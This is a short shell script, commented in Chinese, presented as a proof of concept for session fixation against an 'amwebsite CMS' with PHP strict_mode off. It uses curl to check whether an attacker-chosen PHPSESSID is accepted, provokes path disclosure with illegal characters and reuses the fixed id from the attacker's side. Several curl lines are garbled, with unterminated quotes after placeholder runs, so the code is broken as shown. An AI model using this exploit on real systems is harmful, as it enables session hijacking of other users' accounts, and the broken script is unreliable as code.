#!/bin/sh
# amwebsite CMS_Session_ID 会话固定 PoC（服务端 strict_mode=Off）
HOST="${1:-target75.example.com}"; SID="${2:-fixatedsid20261108001}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"
echo "[1] 无 Cookie 基线（服务端生成新 id）"
curl -sk -A "$UA" -D - -o /dev/null "https://$HOST/" | grep -i set-cookie
echo "[2] 自选 id 连发 5 次（无 set-cookie = 被采纳）"
i=1; while [ $i -le 5 ]; do
 printf ' req%s -> ' $i
 curl -sk -A "$UA" -o /dev/null -w 'code=%{http_code} size=%{size_download} ' -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 curl -sk -A "$UA" -D - -o /dev/null -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 i=$((i+1)); sleep 1
done
echo "[3] 非法字符 -> 路径泄露"
curl -sk -A "$UA" -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
echo "[4] 攻击者侧复用同一 id"
curl -sk -A "$UA" -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
